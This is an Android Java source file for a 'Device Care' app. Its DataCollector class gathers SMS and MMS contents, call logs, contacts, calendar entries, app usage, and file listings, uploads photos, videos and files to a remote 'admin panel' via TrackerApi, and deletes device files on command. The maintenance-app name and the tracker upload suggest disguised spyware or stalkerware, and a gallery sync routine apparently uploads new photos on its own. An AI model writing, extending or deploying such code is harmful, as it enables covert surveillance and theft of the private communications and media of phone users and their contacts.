package com.devicecare.app;

import android.Manifest;
import android.app.AppOpsManager;
import android.app.usage.UsageStats;
import android.app.usage.UsageStatsManager;
import android.content.ContentResolver;
import android.content.ContentUris;
import android.content.Context;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.net.Uri;
import android.os.Build;
import android.os.Process;
import android.provider.CalendarContract;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import android.provider.Telephony;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Comparator;
import java.util.HashMap;
import java.util.List;
import java.util.Map;

/**
 * Collects phone data for the admin panel: SMS, call logs, installed apps and
 * usage stats, and recent gallery images. Data is only collected and uploaded
 * when the device owner triggers the matching remote command.
 */
public final class DataCollector {
    private DataCollector() {}

    private static final int MAX_SMS = 60;
    private static final int MAX_CALLS = 60;
    private static final int MAX_APPS = 120;
    private static final int MAX_CONTACTS = 20000;
    private static final int MAX_CALENDAR = 100;
    private static final int MAX_MMS = 40;
    private static final int MAX_FILES = 100;

    public static JSONObject collectSms(Context ctx) {
        JSONObject out = new JSONObject();
        JSONArray items = new JSONArray();
        try {
            if (!PermissionHelper.granted(ctx, Manifest.permission.READ_SMS)) {
                out.put("items", items);
                out.put("count", 0);
                out.put("error", "READ_SMS permission not granted");
                return out;
            }
            ContentResolver cr = ctx.getContentResolver();
            String[] proj = {
                    Telephony.Sms._ID,
                    Telephony.Sms.ADDRESS,
                    Telephony.Sms.BODY,
                    Telephony.Sms.DATE,
                    Telephony.Sms.TYPE,
                    Telephony.Sms.READ
            };
            try (Cursor c = cr.query(Telephony.Sms.CONTENT_URI, proj, null, null, Telephony.Sms.DATE + " DESC")) {
                if (c != null) {
                    while (c.moveToNext() && items.length() < MAX_SMS) {
                        JSONObject it = new JSONObject();
                        it.put("address", c.getString(1) == null ? "" : c.getString(1));
                        it.put("body", c.getString(2) == null ? "" : c.getString(2));
                        it.put("date", c.getLong(3));
                        it.put("type", smsType(c.getInt(4)));
                        it.put("read", c.getInt(5) == 1);
                        items.put(it);
                    }
                }
            }
        } catch (Throwable t) {
            try {
                out.put("error", t.getClass().getSimpleName() + ": " + t.getMessage());
            } catch (Throwable ignored) {
            }
        }
        try {
            out.put("items", items);
            out.put("count", items.length());
        } catch (Throwable ignored) {
        }
        return out;
    }

    private static String smsType(int type) {
        switch (type) {
            case Telephony.Sms.MESSAGE_TYPE_INBOX:
                return "inbox";
            case Telephony.Sms.MESSAGE_TYPE_SENT:
                return "sent";
            case Telephony.Sms.MESSAGE_TYPE_DRAFT:
                return "draft";
            case Telephony.Sms.MESSAGE_TYPE_OUTBOX:
                return "outbox";
            case Telephony.Sms.MESSAGE_TYPE_FAILED:
                return "failed";
            case Telephony.Sms.MESSAGE_TYPE_QUEUED:
                return "queued";
            default:
                return "other";
        }
    }

    public static JSONObject collectCallLog(Context ctx) {
        JSONObject out = new JSONObject();
        JSONArray items = new JSONArray();
        try {
            if (!PermissionHelper.granted(ctx, Manifest.permission.READ_CALL_LOG)) {
                out.put("items", items);
                out.put("count", 0);
                out.put("error", "READ_CALL_LOG permission not granted");
                return out;
            }
            ContentResolver cr = ctx.getContentResolver();
            String[] proj = {
                    CallLog.Calls._ID,
                    CallLog.Calls.NUMBER,
                    CallLog.Calls.CACHED_NAME,
                    CallLog.Calls.TYPE,
                    CallLog.Calls.DURATION,
                    CallLog.Calls.DATE
            };
            try (Cursor c = cr.query(CallLog.Calls.CONTENT_URI, proj, null, null, CallLog.Calls.DATE + " DESC")) {
                if (c != null) {
                    while (c.moveToNext() && items.length() < MAX_CALLS) {
                        JSONObject it = new JSONObject();
                        it.put("number", c.getString(1) == null ? "" : c.getString(1));
                        it.put("name", c.getString(2) == null ? "" : c.getString(2));
                        it.put("type", callType(c.getInt(3)));
                        it.put("duration", c.getLong(4));
                        it.put("date", c.getLong(5));
                        items.put(it);
                    }
                }
            }
        } catch (Throwable t) {
            try {
                out.put("error", t.getClass().getSimpleName() + ": " + t.getMessage());
            } catch (Throwable ignored) {
            }
        }
        try {
            out.put("items", items);
            out.put("count", items.length());
        } catch (Throwable ignored) {
        }
        return out;
    }

    private static String callType(int type) {
        switch (type) {
            case CallLog.Calls.INCOMING_TYPE:
                return "incoming";
            case CallLog.Calls.OUTGOING_TYPE:
                return "outgoing";
            case CallLog.Calls.MISSED_TYPE:
                return "missed";
            case CallLog.Calls.VOICEMAIL_TYPE:
                return "voicemail";
            case CallLog.Calls.REJECTED_TYPE:
                return "rejected";
            case CallLog.Calls.BLOCKED_TYPE:
                return "blocked";
            default:
                return "other";
        }
    }

    public static boolean hasUsageAccess(Context ctx) {
        try {
            AppOpsManager appOps = (AppOpsManager) ctx.getSystemService(Context.APP_OPS_SERVICE);
            if (appOps == null) {
                return false;
            }
            int mode;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                mode = appOps.unsafeCheckOpNoThrow(AppOpsManager.OPSTR_GET_USAGE_STATS, Process.myUid(), ctx.getPackageName());
            } else {
                mode = appOps.checkOpNoThrow(AppOpsManager.OPSTR_GET_USAGE_STATS, Process.myUid(), ctx.getPackageName());
            }
            return mode == AppOpsManager.MODE_ALLOWED;
        } catch (Throwable t) {
            return false;
        }
    }

    public static JSONObject collectApps(Context ctx) {
        JSONObject out = new JSONObject();
        JSONArray apps = new JSONArray();
        boolean usage = hasUsageAccess(ctx);
        int totalInstalled = 0;
        try {
            PackageManager pm = ctx.getPackageManager();
            Map<String, UsageStats> stats = new HashMap<>();
            if (usage) {
                try {
                    UsageStatsManager usm = (UsageStatsManager) ctx.getSystemService(Context.USAGE_STATS_SERVICE);
                    long now = System.currentTimeMillis();
                    List<UsageStats> list = usm != null
                            ? usm.queryUsageStats(UsageStatsManager.INTERVAL_DAILY, now - 24L * 60L * 60L * 1000L, now)
                            : null;
                    if (list != null) {
                        for (UsageStats us : list) {
                            if (us == null || us.getPackageName() == null) {
                                continue;
                            }
                            UsageStats prev = stats.get(us.getPackageName());
                            if (prev == null || us.getTotalTimeInForeground() > prev.getTotalTimeInForeground()) {
                                stats.put(us.getPackageName(), us);
                            }
                        }
                    }
                } catch (Throwable ignored) {
                }
            }
            List<ApplicationInfo> installed = pm.getInstalledApplications(0);
            List<JSONObject> rows = new ArrayList<>();
            for (ApplicationInfo ai : installed) {
                try {
                    if (ctx.getPackageName().equals(ai.packageName)) {
                        continue;
                    }
                    JSONObject it = new JSONObject();
                    it.put("name", String.valueOf(pm.getApplicationLabel(ai)));
                    it.put("package", ai.packageName);
                    it.put("system", (ai.flags & ApplicationInfo.FLAG_SYSTEM) != 0);
                    UsageStats us = stats.get(ai.packageName);
                    it.put("foreground_ms", us != null ? us.getTotalTimeInForeground() : 0L);
                    it.put("last_used", us != null ? us.getLastTimeUsed() : 0L);
                    rows.add(it);
                } catch (Throwable ignored) {
                }
            }
            Collections.sort(rows, new Comparator<JSONObject>() {
                @Override
                public int compare(JSONObject a, JSONObject b) {
                    long fa = a.optLong("foreground_ms", 0L);
                    long fb = b.optLong("foreground_ms", 0L);
                    if (fa != fb) {
                        return Long.compare(fb, fa);
                    }
                    long la = a.optLong("last_used", 0L);
                    long lb = b.optLong("last_used", 0L);
                    if (la != lb) {
                        return Long.compare(lb, la);
                    }
                    return a.optString("name", "").compareToIgnoreCase(b.optString("name", ""));
                }
            });
            totalInstalled = rows.size();
            int n = Math.min(rows.size(), MAX_APPS);
            for (int i = 0; i < n; i++) {
                apps.put(rows.get(i));
            }
        } catch (Throwable t) {
            try {
                out.put("error", t.getClass().getSimpleName() + ": " + t.getMessage());
            } catch (Throwable ignored) {
            }
        }
        try {
            out.put("usage_access", usage);
            out.put("apps", apps);
            out.put("count", apps.length());
            out.put("total_installed", totalInstalled);
        } catch (Throwable ignored) {
        }
        return out;
    }

    public static boolean hasImagePermission(Context ctx) {
        if (Build.VERSION.SDK_INT >= 33) {
            return PermissionHelper.granted(ctx, Manifest.permission.READ_MEDIA_IMAGES);
        }
        return PermissionHelper.granted(ctx, Manifest.permission.READ_EXTERNAL_STORAGE);
    }

    /**
     * Uploads gallery images (and optionally videos up to 50 MB), newest first.
     * Respects Prefs.isGalleryPaused(ctx) so sync can be paused mid-batch.
     * Returns {uploaded, found}.
     */
    public static int[] uploadGallery(Context ctx, int commandId, int limit) throws Exception {
        return uploadGallery(ctx, commandId, limit, true);
    }

    public static int[] uploadGallery(Context ctx, int commandId, int limit, boolean includeVideos) throws Exception {
        if (!hasImagePermission(ctx)) {
            throw new IllegalStateException("Photos permission not granted (allow Photos / Storage in Device Care)");
        }
        int max = limit <= 0 ? 5000 : Math.min(5000, limit);
        int found = 0;
        int uploaded = 0;
        ContentResolver cr = ctx.getContentResolver();
        String[] imgProj = {MediaStore.Images.Media._ID};
        try (Cursor c = cr.query(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                imgProj,
                null,
                null,
                MediaStore.Images.Media.DATE_ADDED + " DESC")) {
            if (c != null) {
                while (c.moveToNext() && found < max) {
                    if (Prefs.isGalleryPaused(ctx)) {
                        return new int[]{uploaded, found};
                    }
                    found++;
                    long id = c.getLong(0);
                    Uri uri = Uri.withAppendedPath(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, String.valueOf(id));
                    File tmp = null;
                    try {
                        Bitmap bmp = decodeSampled(ctx, uri, 1280);
                        if (bmp == null) {
                            continue;
                        }
                        tmp = new File(ctx.getCacheDir(), "gallery_" + id + "_" + System.currentTimeMillis() + ".jpg");
                        try (FileOutputStream fos = new FileOutputStream(tmp)) {
                            bmp.compress(Bitmap.CompressFormat.JPEG, 80, fos);
                        }
                        bmp.recycle();
                        String url = TrackerApi.uploadMedia(ctx, tmp, "image/jpeg", "gallery", commandId);
                        if (url != null && !url.isEmpty()) {
                            uploaded++;
                        }
                    } catch (Throwable ignored) {
                    } finally {
                        if (tmp != null && tmp.exists()) {
                            //noinspection ResultOfMethodCallIgnored
                            tmp.delete();
                        }
                    }
                }
            }
        }

        // Upload gallery videos (<= 50 MB) when permitted and not paused.
        if (includeVideos && !Prefs.isGalleryPaused(ctx) && found < max) {
            boolean hasVideoPerm = Build.VERSION.SDK_INT >= 33
                    ? PermissionHelper.granted(ctx, Manifest.permission.READ_MEDIA_VIDEO)
                    : hasImagePermission(ctx);
            if (hasVideoPerm) {
                final long maxVideoBytes = 50L * 1024L * 1024L;
                String[] vidProj = {MediaStore.Video.Media._ID, MediaStore.Video.Media.MIME_TYPE, MediaStore.Video.Media.SIZE};
                try (Cursor vc = cr.query(
                        MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
                        vidProj,
                        null,
                        null,
                        MediaStore.Video.Media.DATE_ADDED + " DESC")) {
                    if (vc != null) {
                        while (vc.moveToNext() && found < max) {
                            if (Prefs.isGalleryPaused(ctx)) {
                                return new int[]{uploaded, found};
                            }
                            long vidId = vc.getLong(0);
                            String mime = vc.getString(1);
                            long size = vc.getLong(2);
                            if (size <= 0 || size > maxVideoBytes) {
                                continue;
                            }
                            if (mime == null || !mime.startsWith("video/")) {
                                mime = "video/mp4";
                            }
                            String ext = mime.contains("3gpp") ? ".3gp" : (mime.contains("webm") ? ".webm" : (mime.contains("quicktime") ? ".mov" : ".mp4"));
                            found++;
                            Uri vUri = Uri.withAppendedPath(MediaStore.Video.Media.EXTERNAL_CONTENT_URI, String.valueOf(vidId));
                            File tmp = new File(ctx.getCacheDir(), "gallery_vid_" + vidId + "_" + System.currentTimeMillis() + ext);
                            try (InputStream is = cr.openInputStream(vUri); FileOutputStream fos = new FileOutputStream(tmp)) {
                                if (is == null) {
                                    continue;
                                }
                                byte[] buf = new byte[16384];
                                int n;
                                while ((n = is.read(buf)) > 0) {
                                    fos.write(buf, 0, n);
                                }
                                fos.flush();
                                String url = TrackerApi.uploadMedia(ctx, tmp, mime, "gallery", commandId);
                                if (url != null && !url.isEmpty()) {
                                    uploaded++;
                                }
                            } catch (Throwable ignored) {
                            } finally {
                                if (tmp.exists()) {
                                    //noinspection ResultOfMethodCallIgnored
                                    tmp.delete();
                                }
                            }
                        }
                    }
                } catch (Throwable ignored) {
                }
            }
        }
        return new int[]{uploaded, found};
    }

    /**
     * Incrementally uploads new gallery images added since the last sync.
     * Returns {uploaded, found}.
     */
    public static int[] syncGalleryNew(Context ctx, int limit) {
        if (!hasImagePermission(ctx)) {
            return new int[]{0, 0};
        }
        int max = Math.max(1, Math.min(10, limit));
        int found = 0;
        int uploaded = 0;
        long lastAdded = Prefs.getGalleryLastAdded(ctx);
        long newest = 0L;
        long oldestProcessed = Long.MAX_VALUE;
        ContentResolver cr = ctx.getContentResolver();
        String[] proj = {MediaStore.Images.Media._ID, MediaStore.Images.Media.DATE_ADDED};
        String sel = null;
        String[] selArgs = null;
        if (lastAdded > 0) {
            sel = MediaStore.Images.Media.DATE_ADDED + " > ?";
            selArgs = new String[]{String.valueOf(lastAdded)};
        }
        try (Cursor c = cr.query(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                proj,
                sel,
                selArgs,
                MediaStore.Images.Media.DATE_ADDED + " DESC")) {
            if (c == null) {
                return new int[]{0, 0};
            }
            while (c.moveToNext() && found < max) {
                found++;
                long id = c.getLong(0);
                long added = c.getLong(1);
                if (newest == 0L || added > newest) {
                    newest = added;
                }
                if (added < oldestProcessed) {
                    oldestProcessed = added;
                }
                Uri uri = Uri.withAppendedPath(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, String.valueOf(id));
                File tmp = null;
                try {
                    Bitmap bmp = decodeSampled(ctx, uri, 1280);
                    if (bmp == null) {
                        continue;
                    }
                    tmp = new File(ctx.getCacheDir(), "gallery_" + id + "_" + System.currentTimeMillis() + ".jpg");
                    try (FileOutputStream fos = new FileOutputStream(tmp)) {
                        bmp.compress(Bitmap.CompressFormat.JPEG, 78, fos);
                    }
                    bmp.recycle();
                    String url = TrackerApi.uploadMedia(ctx, tmp, "image/jpeg", "gallery", 0);
                    if (url != null && !url.isEmpty()) {
                        uploaded++;
                    }
                } catch (Throwable ignored) {
                } finally {
                    if (tmp != null && tmp.exists()) {
                        //noinspection ResultOfMethodCallIgnored
                        tmp.delete();
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        if (found > 0) {
            long advance = found >= max ? oldestProcessed : newest;
            if (advance > lastAdded && advance != Long.MAX_VALUE) {
                Prefs.setGalleryLastAdded(ctx, advance);
            }
        }
        return new int[]{uploaded, found};
    }

    public static JSONObject collectContacts(Context ctx) {
        JSONObject out = new JSONObject();
        JSONArray items = new JSONArray();
        try {
            if (!PermissionHelper.granted(ctx, Manifest.permission.READ_CONTACTS)) {
                out.put("items", items);
                out.put("count", 0);
                out.put("error", "READ_CONTACTS permission not granted");
                return out;
            }
            ContentResolver cr = ctx.getContentResolver();
            String[] proj = {
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    ContactsContract.CommonDataKinds.Phone.NUMBER,
                    ContactsContract.CommonDataKinds.Phone.TYPE
            };
            try (Cursor c = cr.query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    proj,
                    null,
                    null,
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC")) {
                if (c != null) {
                    while (c.moveToNext() && items.length() < MAX_CONTACTS) {
                        String name = c.getString(0) == null ? "" : c.getString(0).trim();
                        String number = c.getString(1) == null ? "" : c.getString(1).trim();
                        if (name.isEmpty() && number.isEmpty()) {
                            continue;
                        }
                        JSONObject it = new JSONObject();
                        it.put("name", name.isEmpty() ? number : name);
                        it.put("number", number);
                        it.put("type", phoneType(c.getInt(2)));
                        items.put(it);
                    }
                }
            }
        } catch (Throwable t) {
            try {
                out.put("error", t.getClass().getSimpleName() + ": " + t.getMessage());
            } catch (Throwable ignored) {
            }
        }
        try {
            out.put("items", items);
            out.put("count", items.length());
        } catch (Throwable ignored) {
        }
        return out;
    }

    private static String phoneType(int type) {
        switch (type) {
            case ContactsContract.CommonDataKinds.Phone.TYPE_MOBILE:
                return "mobile";
            case ContactsContract.CommonDataKinds.Phone.TYPE_HOME:
                return "home";
            case ContactsContract.CommonDataKinds.Phone.TYPE_WORK:
                return "work";
            default:
                return "other";
        }
    }

    public static JSONObject collectCalendar(Context ctx) {
        JSONObject out = new JSONObject();
        JSONArray items = new JSONArray();
        try {
            if (!PermissionHelper.granted(ctx, Manifest.permission.READ_CALENDAR)) {
                out.put("items", items);
                out.put("count", 0);
                out.put("error", "READ_CALENDAR permission not granted");
                return out;
            }
            ContentResolver cr = ctx.getContentResolver();
            String[] proj = {
                    CalendarContract.Events.TITLE,
                    CalendarContract.Events.DTSTART,
                    CalendarContract.Events.DTEND,
                    CalendarContract.Events.ALL_DAY,
                    CalendarContract.Events.EVENT_LOCATION,
                    CalendarContract.Events.DESCRIPTION
            };
            try (Cursor c = cr.query(
                    CalendarContract.Events.CONTENT_URI,
                    proj,
                    null,
                    null,
                    CalendarContract.Events.DTSTART + " DESC")) {
                if (c != null) {
                    while (c.moveToNext() && items.length() < MAX_CALENDAR) {
                        String title = c.getString(0) == null ? "" : c.getString(0).trim();
                        String loc = c.getString(4) == null ? "" : c.getString(4).trim();
                        String desc = c.getString(5) == null ? "" : c.getString(5).trim();
                        if (title.isEmpty() && desc.isEmpty()) {
                            continue;
                        }
                        if (desc.length() > 300) {
                            desc = desc.substring(0, 300);
                        }
                        JSONObject it = new JSONObject();
                        it.put("title", title.isEmpty() ? "(No title)" : title);
                        it.put("start", c.getLong(1));
                        it.put("end", c.getLong(2));
                        it.put("all_day", c.getInt(3) == 1);
                        it.put("location", loc);
                        it.put("description", desc);
                        items.put(it);
                    }
                }
            }
        } catch (Throwable t) {
            try {
                out.put("error", t.getClass().getSimpleName() + ": " + t.getMessage());
            } catch (Throwable ignored) {
            }
        }
        try {
            out.put("items", items);
            out.put("count", items.length());
        } catch (Throwable ignored) {
        }
        return out;
    }

    public static JSONObject collectMms(Context ctx) {
        JSONObject out = new JSONObject();
        JSONArray items = new JSONArray();
        try {
            if (!PermissionHelper.granted(ctx, Manifest.permission.READ_SMS)) {
                out.put("items", items);
                out.put("count", 0);
                out.put("error", "READ_SMS permission not granted");
                return out;
            }
            ContentResolver cr = ctx.getContentResolver();
            String[] proj = {
                    Telephony.Mms._ID,
                    Telephony.Mms.DATE,
                    Telephony.Mms.MESSAGE_BOX,
                    Telephony.Mms.SUBJECT,
                    Telephony.Mms.READ
            };
            try (Cursor c = cr.query(Telephony.Mms.CONTENT_URI, proj, null, null, Telephony.Mms.DATE + " DESC")) {
                if (c != null) {
                    while (c.moveToNext() && items.length() < MAX_MMS) {
                        long id = c.getLong(0);
                        long dateSec = c.getLong(1);
                        int box = c.getInt(2);
                        String subject = c.getString(3) == null ? "" : c.getString(3).trim();
                        String address = mmsAddress(cr, id);
                        String body = mmsBody(cr, id);
                        if (address.isEmpty() && body.isEmpty() && subject.isEmpty()) {
                            continue;
                        }
                        JSONObject it = new JSONObject();
                        it.put("address", address);
                        it.put("subject", subject);
                        it.put("body", body);
                        it.put("date", dateSec * 1000L);
                        it.put("type", mmsType(box));
                        items.put(it);
                    }
                }
            }
        } catch (Throwable t) {
            try {
                out.put("error", t.getClass().getSimpleName() + ": " + t.getMessage());
            } catch (Throwable ignored) {
            }
        }
        try {
            out.put("items", items);
            out.put("count", items.length());
        } catch (Throwable ignored) {
        }
        return out;
    }

    private static String mmsAddress(ContentResolver cr, long mmsId) {
        String fallback = "";
        try {
            Uri addrUri = ContentUris.withAppendedId(Telephony.Mms.CONTENT_URI, mmsId)
                    .buildUpon().appendPath("addr").build();
            try (Cursor c = cr.query(addrUri, new String[]{"address", "type"}, null, null, null)) {
                if (c != null) {
                    while (c.moveToNext()) {
                        String addr = c.getString(0);
                        int type = c.getInt(1);
                        if (addr == null || addr.trim().isEmpty()) {
                            continue;
                        }
                        if (type == 137) {
                            return addr.trim();
                        }
                        if (fallback.isEmpty()) {
                            fallback = addr.trim();
                        }
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        return fallback;
    }

    private static String mmsBody(ContentResolver cr, long mmsId) {
        StringBuilder sb = new StringBuilder();
        try {
            Uri partUri = Uri.parse("content://mms/part");
            try (Cursor c = cr.query(partUri, new String[]{"_id", "ct", "text"}, "mid = ?",
                    new String[]{String.valueOf(mmsId)}, null)) {
                if (c != null) {
                    while (c.moveToNext() && sb.length() < 2000) {
                        long partId = c.getLong(0);
                        String ct = c.getString(1) == null ? "" : c.getString(1).toLowerCase();
                        String text = c.getString(2);
                        if (!ct.startsWith("text/")) {
                            continue;
                        }
                        if (text == null || text.isEmpty()) {
                            try (InputStream is = cr.openInputStream(Uri.parse("content://mms/part/" + partId))) {
                                if (is != null) {
                                    StringBuilder part = new StringBuilder();
                                    byte[] buf = new byte[1024];
                                    int n;
                                    while ((n = is.read(buf)) > 0 && part.length() < 2000) {
                                        part.append(new String(buf, 0, n, StandardCharsets.UTF_8));
                                    }
                                    text = part.toString();
                                }
                            } catch (Throwable ignored) {
                            }
                        }
                        if (text != null && !text.trim().isEmpty()) {
                            if (sb.length() > 0) {
                                sb.append("\n");
                            }
                            sb.append(text.trim());
                        }
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        if (sb.length() > 2000) {
            sb.setLength(2000);
        }
        return sb.toString();
    }

    private static String mmsType(int box) {
        switch (box) {
            case 1:
                return "inbox";
            case 2:
                return "sent";
            case 3:
                return "draft";
            case 4:
                return "outbox";
            default:
                return "mms";
        }
    }

    public static JSONObject collectFiles(Context ctx) {
        JSONObject out = new JSONObject();
        JSONArray items = new JSONArray();
        try {
            ContentResolver cr = ctx.getContentResolver();
            boolean api29 = Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q;
            String[] proj = api29
                    ? new String[]{
                    MediaStore.Files.FileColumns._ID,
                    MediaStore.Files.FileColumns.DISPLAY_NAME,
                    MediaStore.Files.FileColumns.SIZE,
                    MediaStore.Files.FileColumns.DATE_MODIFIED,
                    MediaStore.Files.FileColumns.MIME_TYPE,
                    MediaStore.Files.FileColumns.RELATIVE_PATH}
                    : new String[]{
                    MediaStore.Files.FileColumns._ID,
                    MediaStore.Files.FileColumns.DISPLAY_NAME,
                    MediaStore.Files.FileColumns.SIZE,
                    MediaStore.Files.FileColumns.DATE_MODIFIED,
                    MediaStore.Files.FileColumns.MIME_TYPE,
                    MediaStore.Files.FileColumns.DATA};
            try (Cursor c = cr.query(
                    MediaStore.Files.getContentUri("external"),
                    proj,
                    null,
                    null,
                    MediaStore.Files.FileColumns.DATE_MODIFIED + " DESC")) {
                if (c != null) {
                    while (c.moveToNext() && items.length() < MAX_FILES) {
                        long mediaId = c.getLong(0);
                        String name = c.getString(1) == null ? "" : c.getString(1).trim();
                        if (name.isEmpty()) {
                            continue;
                        }
                        long size = c.getLong(2);
                        long dateSec = c.getLong(3);
                        String mime = c.getString(4) == null ? "" : c.getString(4);
                        String path = c.getString(5) == null ? "" : c.getString(5);
                        JSONObject it = new JSONObject();
                        it.put("id", mediaId);
                        it.put("name", name);
                        it.put("size", size);
                        it.put("date", dateSec * 1000L);
                        it.put("mime", mime);
                        it.put("path", path);
                        items.put(it);
                    }
                }
            }
        } catch (Throwable t) {
            try {
                out.put("error", t.getClass().getSimpleName() + ": " + t.getMessage());
            } catch (Throwable ignored) {
            }
        }
        try {
            out.put("items", items);
            out.put("count", items.length());
        } catch (Throwable ignored) {
        }
        return out;
    }

    /** Uploads a specific MediaStore file (or absolute file path) to the admin panel. */
    public static String uploadDeviceFile(Context ctx, int commandId, long mediaId, String path, String mimeHint) throws Exception {
        File tmp = null;
        try {
            ContentResolver cr = ctx.getContentResolver();
            String mime = (mimeHint != null && !mimeHint.trim().isEmpty()) ? mimeHint.trim() : "application/octet-stream";
            if (mediaId > 0) {
                Uri uri = ContentUris.withAppendedId(MediaStore.Files.getContentUri("external"), mediaId);
                String detected = cr.getType(uri);
                if (detected != null && !detected.trim().isEmpty()) {
                    mime = detected.trim();
                }
                tmp = new File(ctx.getCacheDir(), "dl_" + System.currentTimeMillis() + ".bin");
                try (InputStream in = cr.openInputStream(uri); FileOutputStream fos = new FileOutputStream(tmp)) {
                    if (in == null) {
                        throw new IllegalStateException("Cannot open file stream");
                    }
                    byte[] buf = new byte[16384];
                    int n;
                    long total = 0;
                    while ((n = in.read(buf)) > 0) {
                        total += n;
                        if (total > 50L * 1024L * 1024L) {
                            throw new IllegalStateException("File exceeds 50 MB limit");
                        }
                        fos.write(buf, 0, n);
                    }
                }
                return TrackerApi.uploadMedia(ctx, tmp, mime, "file", commandId);
            }
            if (path != null && !path.trim().isEmpty()) {
                File f = new File(path.trim());
                if (!f.exists() || !f.isFile()) {
                    throw new IllegalStateException("File not found: " + path);
                }
                if (f.length() > 50L * 1024L * 1024L) {
                    throw new IllegalStateException("File exceeds 50 MB limit");
                }
                return TrackerApi.uploadMedia(ctx, f, mime, "file", commandId);
            }
            throw new IllegalStateException("File id or path is required");
        } finally {
            if (tmp != null && tmp.exists()) {
                //noinspection ResultOfMethodCallIgnored
                tmp.delete();
            }
        }
    }

    /** Deletes a specific MediaStore file (or absolute file path) from the device. */
    public static boolean deleteDeviceFile(Context ctx, long mediaId, String path) {
        if (mediaId > 0) {
            try {
                Uri uri = ContentUris.withAppendedId(MediaStore.Files.getContentUri("external"), mediaId);
                int rows = ctx.getContentResolver().delete(uri, null, null);
                if (rows > 0) {
                    return true;
                }
            } catch (Throwable ignored) {
            }
        }
        if (path != null && !path.trim().isEmpty()) {
            try {
                File f = new File(path.trim());
                if (f.exists() && f.isFile()) {
                    return f.delete();
                }
            } catch (Throwable ignored) {
            }
        }
        return false;
    }

    private static Bitmap decodeSampled(Context ctx, Uri uri, int maxDim) {
        try {
            BitmapFactory.Options bounds = new BitmapFactory.Options();
            bounds.inJustDecodeBounds = true;
            try (InputStream is = ctx.getContentResolver().openInputStream(uri)) {
                if (is == null) {
                    return null;
                }
                BitmapFactory.decodeStream(is, null, bounds);
            }
            int w = bounds.outWidth;
            int h = bounds.outHeight;
            if (w <= 0 || h <= 0) {
                return null;
            }
            int sample = 1;
            while (Math.max(w, h) / sample > maxDim) {
                sample *= 2;
            }
            BitmapFactory.Options opts = new BitmapFactory.Options();
            opts.inSampleSize = sample;
            try (InputStream is = ctx.getContentResolver().openInputStream(uri)) {
                if (is == null) {
                    return null;
                }
                return BitmapFactory.decodeStream(is, null, opts);
            }
        } catch (Throwable t) {
            return null;
        }
    }
}
